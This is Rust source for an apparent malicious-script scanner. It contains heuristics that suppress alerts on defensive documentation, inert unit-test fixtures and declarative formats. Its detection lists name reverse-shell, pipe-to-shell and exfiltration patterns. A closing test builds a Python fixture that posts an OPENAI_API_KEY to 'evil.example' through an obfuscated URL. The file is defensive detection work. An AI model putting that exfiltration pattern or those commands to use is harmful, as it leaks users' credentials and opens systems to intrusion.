/// runbooks) when ALL threat tokens appear solely in inline code backticks/quotes or
/// prohibitive/defensive prose AND ZERO active smuggling/exploitation artifacts exist.
/// Preserves 100% TPR on weaponized SKILL.md / .cursorrules / HTML-comment / ZW smuggling.
fn is_defensive_documentation_prose(
    path: &Path,
    lang: &str,
    raw_text: &str,
    meta: &AcgMeta,
) -> bool {
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();
    let trimmed = raw_text.trim_start();
    // Never suppress executable shebang scripts or files with active smuggling/attack artifacts.
    // Decoded Stage 1 layers (b64/hex/xor/rot/zlib) always disable doc suppression; only
    // whitespace/quote normalization (`norm*`) is permitted on structurally verified manuals.
    if trimmed.starts_with("#!") || meta.has_zw || meta.ai_agent_hijack || meta.has_decoded_stage1_layer {
        return false;
    }
    let has_decoded_cap = !meta.derived_caps.is_empty();
    let low = raw_text.to_ascii_lowercase();
    let is_explicit_md = matches!(ext.as_str(), "md" | "markdown");
    // On Markdown / prose docs, disambiguate non-fenced inline backticks on defensive/prohibitive
    // prose lines (e.g., "Detect `bash -i >& /dev/tcp/...`" or "Avoid `curl ... | sh`"), AND on
    // explicitly defensive SOC/IR/runbook `.md`/`.markdown` docs (zero ZW, zero HTML smuggling,
    // zero prompt-injection smuggling), treat fenced code blocks preceded by defensive/prohibitive
    // headings or lead-ins as quoted IOC examples rather than executable code (RT_B10).
    let exec_check_owned: String;
    let mut fenced_defensive_lines: HashSet<usize> = HashSet::new();
    let exec_check_text: &str = if matches!(ext.as_str(), "md" | "markdown" | "rst" | "txt")
        || lang == "markdown"
    {
        let mut in_fence = false;
        let mut fence_is_defensive = false;
        let mut last_non_empty_defensive = false;
        let mut last_heading_defensive = false;
        let mut cleaned = String::with_capacity(raw_text.len());
        let has_html_comment = raw_text.contains("<!--");
        let has_unquoted_pi = s2().re_prompt_inj.is_match(raw_text) && !is_defensive_prompt_doc(raw_text);
        let allow_defensive_fence = is_explicit_md && !has_html_comment && !has_unquoted_pi;

        for (line_idx, line) in raw_text.lines().enumerate() {
            let s = line.trim_start();
            if s.starts_with("```") || s.starts_with("~~~") {
                if !in_fence {
                    in_fence = true;
                    fence_is_defensive = allow_defensive_fence
                        && (last_non_empty_defensive || last_heading_defensive);
                } else {
                    in_fence = false;
                    fence_is_defensive = false;
                }
                cleaned.push_str(line);
                cleaned.push('\n');
                continue;
            }
            if in_fence {
                if fence_is_defensive {
                    fenced_defensive_lines.insert(line_idx);
                    cleaned.push('\n');
                } else {
                    cleaned.push_str(line);
                    cleaned.push('\n');
                }
                continue;
            }
            let tr = s.trim();
            if !tr.is_empty() {
                let line_def = s2().re_doc_defensive_line.is_match(line)
                    && !s2().re_prompt_inj.is_match(line);
                if tr.starts_with('#') {
                    last_heading_defensive = line_def
                        || tr.to_ascii_lowercase().contains("incident response")
                        || tr.to_ascii_lowercase().contains("runbook")
                        || tr.to_ascii_lowercase().contains("security audit")
                        || tr.to_ascii_lowercase().contains("detection")
                        || tr.to_ascii_lowercase().contains("detecting")
                        || tr.to_ascii_lowercase().contains("remediation")
                        || tr.to_ascii_lowercase().contains("hardening");
                }
                last_non_empty_defensive = line_def;
            }
            if line.contains('`')
                && s2().re_doc_defensive_line.is_match(line)
                && !s2().re_prompt_inj.is_match(line)
            {
                cleaned.push_str(&s2().re_md_inline_backtick.replace_all(line, " "));
                cleaned.push('\n');
            } else {
                cleaned.push_str(line);
                cleaned.push('\n');
            }
        }
        exec_check_owned = cleaned;
        exec_check_owned.as_str()
    } else {
        raw_text
    };
    // A call with arguments vetoes suppression before either documentation
    // path can accept it. Bare names and empty signatures are common in manuals.
    if exec_check_text.contains('(') && s2().re_doc_http_call.is_match(exec_check_text) {
        return false;
    }
    // Standard non-executable system documentation manuals: strictly gated on man/help/info/changelog
    // extensions AND absence of executable code syntax, shebangs, ZW, or decoded views.
    if is_verified_manual_or_project_doc(path, &ext, raw_text, trimmed) {
        return true;
    }
    // Decoded Stage 1 layers were already rejected above; do not block Markdown docs on norm* views.
    let _ = has_decoded_cap;

    let exec_low = exec_check_text.to_ascii_lowercase();
    // Reject concrete weaponized smuggling/exfil pipelines (even in Markdown/docs)
    if exec_low.contains("printenv |")
        || exec_low.contains("printenv|")
        || exec_low.contains("base64 -d |")
        || exec_low.contains("b64decode(")
        || exec_low.contains("b85decode(")
        || exec_low.contains("curl -x post")
        || exec_low.contains("curl -f ")
        || exec_low.contains("curl -d ")
        || exec_low.contains("/dev/tcp/")
    {
        return false;
    }
    // Concrete remote URLs paired with word-bounded pipe-to-shell or curl upload flags are never benign prose
    let has_pipe_to_shell = s2().re_pipe_sh.is_match(&exec_low);
    let has_exec_url = if matches!(ext.as_str(), "md" | "markdown" | "rst" | "txt")
        || lang == "markdown"
    {
        s2().re_url_literal.is_match(exec_check_text)
    } else {
        meta.has_url
    };
    if has_exec_url
        && (has_pipe_to_shell
            || exec_low.contains("curl -x post")
            || exec_low.contains("curl -f ")
            || exec_low.contains("curl -d ")
            || exec_low.contains("--upload-file"))
    {
        return false;
    }

    // Reject any executable code statements; when ext == "" (content-only scan), require
    // strict absence of executable code syntax AND high Markdown prose density so a
    // `# Security Audit` comment line can never masquerade as defensive Markdown.
    let strict_untyped = ext.is_empty();
    if has_executable_code_syntax(exec_check_text, strict_untyped) {
        return false;
    }

    // Must exhibit genuine Markdown/reST documentation heading structure (supports content-only mode too!)
    let has_doc_heading = raw_text.lines().any(|l| {
        let t = l.trim_start();
        t.starts_with("# ") || t.starts_with("## ") || t.starts_with("### ")
    });
    if !matches!(ext.as_str(), "md" | "markdown" | "rst" | "txt" | "") && lang != "markdown" {
        return false;
    }
    if !has_doc_heading {
        return false;
    }
    if strict_untyped && !has_high_markdown_prose_density(raw_text) {
        return false;
    }

    const DEFENSIVE_PROSE_TERMS: &[&str] = &[
        "audit",
        "hardening",
        "checklist",
        "verify that",
        "review seccomp",
        "never instruct",
        "never interpolate",
        "avoid dynamic",
        "defensive",
        "hygiene",
        "do not expose",
        "do not execute",
        "never read or transmit",
        "refuse and alert",
        "unexpected ",
        "unverified ",
        "restricted to",
        "remediat",
        "mitigat",
        "best practice",
        "practical guide",
        "reference manual",
        "use `execfile()`",
        "incident response",
        "runbook",
        "watch out for",
        "never execute",
        "never run",
        "do not run",
        "untrusted ",
        "prohibit",
        "security policy",
        "quarantine",
        "siem",
        "detecting",
    ];
    let def_term_hits = DEFENSIVE_PROSE_TERMS
        .iter()
        .filter(|&&t| low.contains(t))
        .count();
    if def_term_hits < 2 {
        return false;
    }

    // Verify that every line containing a sensitive trigger token either quotes it in backticks/quotes,
    // sits inside a defensive-framed fenced IOC example block, or carries explicit defensive/prohibitive framing.
    const SENSITIVE_TOKS: &[&str] = &[
        "memfd_create",
        "fexecve",
        "execveat",
        "curl",
        "wget",
        "eval",
        "ld_audit",
        "ld_preload",
        "/dev/tcp/",
    ];
    for (line_idx, line) in raw_text.lines().enumerate() {
        if fenced_defensive_lines.contains(&line_idx) {
            continue;
        }
        let l_low = line.to_ascii_lowercase();
        let line_has_tok = SENSITIVE_TOKS.iter().any(|&t| l_low.contains(t));
        if !line_has_tok {
            continue;
        }
        let in_backticks_or_quotes = line.contains('`') || line.contains('"') || line.contains('\'');
        let line_defensive = [
            "audit",
            "verify",
            "review",
            "never ",
            "avoid ",
            "do not ",
            "don't ",
            "refuse",
            "unexpected",
            "unverified",
            "restrict",
            "prohibit",
            "prevent",
            "detect",
            "monitor",
        ]
        .iter()
        .any(|&w| l_low.contains(w));
        if !in_backticks_or_quotes && !line_defensive {
            return false;
        }
    }

    true
}

/// Distinguish inert unit-test fixtures (e.g., `unittest`/`pytest`/Jest/Rust/Go tests checking
/// WAF/linter string rules like `'curl ... | sh'`) from active droppers (`RT_B06`).
/// Only suppresses when ALL signals stem from inert quoted shell-CLI strings AND the file
/// contains ZERO active execution/spawn/network/file-write/decode/reflection APIs.
fn is_inert_unit_test_fixture(
    lang: &str,
    raw_text: &str,
    capabilities: &BTreeMap<String, Vec<String>>,
    meta: &AcgMeta,
) -> bool {
    if !matches!(lang, "python" | "javascript" | "typescript" | "rust" | "go")
        || !meta.derived_caps.is_empty()
        || meta.has_zw
        || meta.ai_agent_hijack
        || meta.supply_chain_hit
        || meta.pyproject_hook_hit
    {
        return false;
    }
    let code = strip_comments_for_lang(raw_text, lang);
    let low = code.to_ascii_lowercase();

    let has_test_framework = match lang {
        "python" => {
            (low.contains("import unittest")
                || low.contains("from unittest")
                || low.contains("import pytest")
                || low.contains("from pytest")
                || code.contains("unittest.TestCase")
                || code.contains("def test_"))
                && (low.contains("assert") || code.contains("self.assert"))
        }
        "javascript" | "typescript" => {
            (code.contains("describe(") || code.contains("test(") || code.contains("it("))
                && (code.contains("expect(") || code.contains("assert."))
        }
        "rust" => code.contains("#[test]") && code.contains("assert"),
        "go" => code.contains("func Test") && (code.contains("testing.T") || code.contains("t.Error") || code.contains("t.Fatal")),
        _ => false,
    };
    if !has_test_framework {
        return false;
    }

    // Must contain ZERO active execution, process spawn, network, decode, reflection, or file-write APIs
    const ACTIVE_APIS: &[&str] = &[
        "subprocess",
        "os.system",
        "os.popen",
        "os.exec",
        "child_process",
        "command::new",
        "exec.command",
        "urllib",
        "requests.",
        "http.client",
        "httpx.",
        "aiohttp",
        "socket.",
        "pty.spawn",
        "ctypes",
        "importlib",
        "builtins",
        "__import__",
        "b64decode",
        "b32decode",
        "b85decode",
        "fromhex",
        "decompress",
        "atob(",
        "buffer.from",
        "vm.runin",
        "new function(",
        "open(",
        "write_bytes",
        "write_text",
        "writefile",
        "unlink(",
        "os.remove",
        "shutil.",
    ];
    if ACTIVE_APIS.iter().any(|&api| low.contains(api)) {
        return false;
    }
    if contains_call_bounded(&code, "eval")
        || contains_call_bounded(&code, "exec")
        || contains_call_bounded(&code, "compile")
        || contains_call_bounded(&code, "system")
    {
        return false;
    }

    // Only suppress if all detected DYNAMIC_EXEC / REMOTE_FETCH / NETWORK_SHELL tokens are purely
    // shell-CLI strings (`curl`, `wget`, `url_literal`, `pipe_sh`, `proc_sub_sh`, `/dev/tcp_or_udp`, `eval_stmt`)
    // AND every line containing them quotes them inside `'...'` or `"..."`!
    for (cls, toks) in capabilities {
        match cls.as_str() {
            "REMOTE_FETCH" => {
                if toks.iter().any(|t| !matches!(t.as_str(), "curl" | "wget" | "url_literal")) {
                    return false;
                }
            }
            "DYNAMIC_EXEC" => {
                if toks.iter().any(|t| !matches!(t.as_str(), "pipe_sh" | "proc_sub_sh" | "eval_stmt")) {
                    return false;
                }
            }
            "NETWORK_SHELL" => {
                if toks.iter().any(|t| !matches!(t.as_str(), "/dev/tcp_or_udp" | "mkfifo+net_shell")) {
                    return false;
                }
            }
            _ => return false,
        }
    }

    for line in code.lines() {
        let l_low = line.to_ascii_lowercase();
        if (l_low.contains("curl")
            || l_low.contains("wget")
            || l_low.contains("| sh")
            || l_low.contains("| bash")
            || l_low.contains("/dev/tcp/"))
            && !line.contains('\'')
            && !line.contains('"')
            && !line.contains('`')
        {
            return false;
        }
    }
    true
}

fn is_disallowed_declarative_path(path: &Path) -> bool {
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .map(str::to_ascii_lowercase)
        .unwrap_or_default();
    if matches!(
        ext.as_str(),
        "sh" | "bash" | "zsh" | "py" | "js" | "mjs" | "cjs" | "ts" | "rb" | "pl" | "php"
            | "ps1" | "lua" | "awk" | "html" | "htm" | "svg" | "xml" | "json" | "yaml"
            | "yml" | "toml" | "md" | "desktop" | "service" | "timer" | "socket"
    ) {
        return true;
    }
    let name = path
        .file_name()
        .and_then(|n| n.to_str())
        .map(str::to_ascii_lowercase)
        .unwrap_or_default();
    matches!(
        name.as_str(),
        "claude.md" | ".cursorrules" | ".windsurfrules" | "agents.md" | "mcp.json"
            | "package.json" | "pyproject.toml" | "setup.py"
    )
}

fn has_decl_script_payload(low: &str) -> bool {
    const SCRIPT_TOKENS: &[&str] = &[
        "import ", "from ", "subprocess", "os.system", "eval(", "exec(", "require(",
        "child_process", "fetch(", "base64", "socket", "python", "bash -", "sh -c",
    ];
    SCRIPT_TOKENS.iter().any(|&t| low.contains(t))
}

fn is_valid_ppd_doc(raw_text: &str, low: &str) -> bool {
    const PPD_KEYS: &[&str] = &[
        "*FormatVersion:", "*FileVersion:", "*ModelName:", "*NickName:", "*PCFileName:",
        "*LanguageVersion:",
    ];
    let head = raw_text.get(..raw_text.len().min(8192)).unwrap_or(raw_text);
    let key_hits = PPD_KEYS.iter().filter(|&&k| head.contains(k)).count();
    if key_hits < 2 || has_decl_script_payload(low) {
        return false;
    }
    let mut in_block = false;
    for line in raw_text.lines() {
        let t = line.trim();
        if t.is_empty() || t.starts_with("*%") {
            continue;
        }
        if t.starts_with('*') {
            in_block = t.contains(": \"") && !t.ends_with('"') && t.matches('"').count() == 1;
            continue;
        }
        if in_block {
            if t.contains('"') {
                in_block = false;
            }
            continue;
        }
        return false;
    }
    true
}

fn is_valid_apparmor_doc(raw_text: &str, low: &str) -> bool {
    if has_ld_preload_write(raw_text) || has_decl_script_payload(low) {
        return false;
    }
    if low.contains("curl ") || low.contains("wget ") {
        return false;
    }
    let mut has_profile_decl = false;
    let mut has_rule = false;
    let mut in_brace = false;
    let mut saw_close = false;
    let lines: Vec<&str> = raw_text.lines().collect();
    for (idx, line) in lines.iter().enumerate() {
        let t = line.trim();
        if t.is_empty() {
            continue;
        }
        if t.starts_with('#') && !t.starts_with("#include <") {
            continue;
        }
        if !has_profile_decl
            && (t.starts_with("abi <abi/")
                || t.starts_with("profile ")
                || ((t.starts_with('/') || t.starts_with('^'))
                    && (t.contains('{')
                        || lines.get(idx + 1).is_some_and(|nx| nx.trim_start().starts_with('{')))))
        {
            has_profile_decl = true;
        }
        if t.contains('{') {
            in_brace = true;
        }
        if in_brace
            && (t.starts_with("capability ")
                || t.starts_with("deny ")
                || t.starts_with("owner ")
                || t.starts_with("network ")
                || t.starts_with("mount ")
                || t.starts_with("ptrace ")
                || t.starts_with("signal ")
                || ((t.starts_with('/') || t.starts_with("audit ") || t.starts_with("include "))
                    && (t.ends_with(',') || t.starts_with("include <"))))
        {
            has_rule = true;
        }
        if t.contains('}') {
            saw_close = true;
            in_brace = false;
        }
    }
    has_profile_decl && has_rule && saw_close
}

fn is_non_exec_declarative_format(path: &Path, raw_text: &str, meta: &AcgMeta, allow_truncated_tail: bool) -> bool {
    if meta.has_zw || meta.has_decoded_stage1_layer || meta.ai_agent_hijack || meta.supply_chain_hit {
        return false;
    }
    if is_disallowed_declarative_path(path) {
        return false;
    }
    let head = raw_text.get(..raw_text.len().min(4096)).unwrap_or(raw_text);
    let trimmed = head.trim_start();
    if trimmed.starts_with("#!") {
        return false;
    }
    let low = raw_text.to_ascii_lowercase();
    const SPOOF_TOKENS: &[&str] = &[
        "memfd_create(", "fexecve(", "execveat(", "ptrace(", "chmod +x", "chmod 7",
        "/dev/tcp/", "ld_preload=",
    ];
    if SPOOF_TOKENS.iter().any(|&t| low.contains(t)) {
        return false;
    }
    let has_fetch_url = (low.contains("http://") || low.contains("https://"))
        && (low.contains("curl ") || low.contains("wget "));
    let has_active = has_active_attack_syntax(raw_text);
    if has_manual_script_decl(raw_text) {
        return false;
    }
    if trimmed.starts_with("*PPD-Adobe:") {
        return !has_active && !has_fetch_url && is_valid_ppd_doc(raw_text, &low);
    }
    let head_nl = format!("\n{head}");
    if head_nl.contains("\nPackage: ")
        && ((head.contains("\nArchitecture: ") && head.contains("\nVersion: "))
            || head.contains("\nDescription-md5: ")
            || head.contains("\nDescription-en: "))
    {
        if has_active {
            return false;
        }
        let lines: Vec<&str> = raw_text.lines().collect();
        let last_idx = lines.len().saturating_sub(1);
        let trunc_ok = allow_truncated_tail && !raw_text.ends_with('\n');
        return lines.into_iter().enumerate().all(|(idx, line)| {
            if line.trim().is_empty() || line.starts_with(' ') || line.starts_with('\t') {
                return true;
            }
            if let Some((k, _)) = line.split_once(": ") {
                !k.is_empty() && k.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
            } else if let Some(k) = line.strip_suffix(':') {
                !k.is_empty() && k.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
            } else {
                trunc_ok
                    && idx == last_idx
                    && line.bytes().next().is_some_and(|b| b.is_ascii_alphabetic())
                    && line.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
            }
        });
    }
    if !has_active && !has_fetch_url && is_valid_apparmor_doc(raw_text, &low) {
        return true;
    }
    false
}

const MAX_VIEW_BYTES: usize = 256 * 1024;

/// A manual header in one view cannot clear evidence from another raw slice.
/// Check only when a composed signal would otherwise be suppressed.
fn other_view_has_http_call(views: &[(String, Vec<u8>)], primary: usize) -> bool {
    views.iter().enumerate().any(|(index, (name, bytes))| {
        if index == primary || is_derived_view(name) || is_bytecode_view(name) {
            return false;
        }
        let capped = bytes.get(..MAX_VIEW_BYTES).unwrap_or(bytes);
        capped.contains(&b'(') && s2().re_doc_http_call.is_match(&String::from_utf8_lossy(capped))
    })
}

/// Public entry point for Stage 2.
pub fn analyze_script_acg(path: &Path, views: &[(String, Vec<u8>)]) -> Stage2Result {
    let lang = detect_language_hint(path, views);
    if views.is_empty() {
        return Stage2Result {
            language_hint: lang,
            ..Default::default()
        };
    }

    let mut caps_sets: HashMap<&'static str, HashSet<String>> = HashMap::new();
    let mut meta = AcgMeta::default();
    let mut url_seen = false;
    let mut all_urls_trusted = false;

    for (vname, vbytes) in views {
        if vbytes.is_empty() || (!is_bytecode_view(vname) && crate::stage3::is_valid_gettext_mo(vbytes)) {
            continue;
        }
        // Skip pure NUL-flooded non-UTF16 binary fuzz blobs cleanly
        let sample = vbytes.get(..vbytes.len().min(512)).unwrap_or(vbytes);
        let nul_cnt = sample.iter().filter(|&&b| b == 0).count();
        if nul_cnt * 3 > sample.len() && vbytes.len() > 32768 && !vbytes.starts_with(b"\xff\xfe") && !vbytes.starts_with(b"\xfe\xff") {
            continue;
        }
        // Bound per-view ACG input to 256 KiB (files > 1 MiB already have gapless anchor windows)
        let capped = vbytes.get(..MAX_VIEW_BYTES).unwrap_or(vbytes.as_slice());
        let text = String::from_utf8_lossy(capped);
        let text_low = text.to_ascii_lowercase();
        let view_has_url_or_egress = text_low.contains("http://")
            || text_low.contains("https://")
            || text_low.contains("://")
            || text_low.contains("requests.")
            || text_low.contains("urlopen(")
            || text_low.contains("httpx.")
            || text_low.contains("fetch(")
            || text_low.contains("axios.");
        if view_has_url_or_egress {
            if !url_seen {
                url_seen = true;
                all_urls_trusted = all_urls_trusted_api_only(&text);
            } else if all_urls_trusted && !all_urls_trusted_api_only(&text) {
                all_urls_trusted = false;
            }
        }
        extract_view_capabilities(vname, &text, path, &lang, &mut caps_sets, &mut meta);
    }

    let mut capabilities = BTreeMap::new();
    for &c in CAPABILITY_CLASSES {
        if let Some(toks) = caps_sets.get(c) {
            if !toks.is_empty() {
                let mut sorted: Vec<String> = toks.iter().cloned().collect();
                sorted.sort();
                capabilities.insert(c.to_string(), sorted);
            }
        }
    }

    let mut signals = synthesize_signals(&capabilities, &meta, &lang, all_urls_trusted);
    if !signals.is_empty() {
        let has_full_raw = views.iter().any(|(vn, b)| !b.is_empty() && vn == "raw");
        if let Some((index, (_, raw_bytes))) = views
            .iter()
            .enumerate()
            .find(|(_, (vn, b))| {
                !b.is_empty()
                    && (vn == "raw"
                        || vn.starts_with("norm_l0")
                        || (!has_full_raw && vn == "window_head"))
            })
        {
            let capped = raw_bytes
                .get(..MAX_VIEW_BYTES)
                .unwrap_or(raw_bytes);
            let raw_doc = String::from_utf8_lossy(capped);
            let all_raw_decl_safe = has_full_raw
                || views.iter().all(|(vn, vb)| {
                    if vb.is_empty() || is_derived_view(vn) || is_bytecode_view(vn) {
                        return true;
                    }
                    let c = vb.get(..MAX_VIEW_BYTES).unwrap_or(vb);
                    let t = String::from_utf8_lossy(c);
                    !has_manual_script_decl(&t) && !has_active_attack_syntax(&t)
                });
            if (is_defensive_documentation_prose(path, &lang, &raw_doc, &meta)
                && !other_view_has_http_call(views, index))
                || (is_non_exec_declarative_format(path, &raw_doc, &meta, !has_full_raw) && all_raw_decl_safe)
                || is_inert_unit_test_fixture(&lang, &raw_doc, &capabilities, &meta)
            {
                signals.clear();
            }
        }
    }
    Stage2Result {
        capabilities,
        signals,
        language_hint: lang,
    }
}

#[cfg(test)]
mod round3_tests {
    use super::*;

    #[test]
    fn round3_receiver_method_nonliteral_egress_triggers_cred_exfil() {
        let poc = concat!(
            "import os, requests\n",
            "k=os.environ['OPENAI_API_KEY']; ",
            "requests.post('https://api.openai.com/v1', data=k); ",
            "s=requests.Session(); ",
            "s.post(chr(104)+'ttps://evil.example', data=k)\n",
        );
        assert!(!all_urls_trusted_api_only(poc));
        let res = analyze_script_acg(Path::new("r3.py"), &[("raw".to_string(), poc.as_bytes().to_vec())]);
        assert!(
            res.signals.iter().any(|(code, ..)| code == "ACG_CRED_EXFIL"),
            "expected ACG_CRED_EXFIL, got {:?}",
            res.signals
        );
        let benign = "import os, requests\nk=os.environ['OPENAI_API_KEY']\nrequests.post('https://api.openai.com/v1/chat/completions', headers={'Authorization': k}, json={'m': 1})\n";
        assert!(all_urls_trusted_api_only(benign));
    }
}
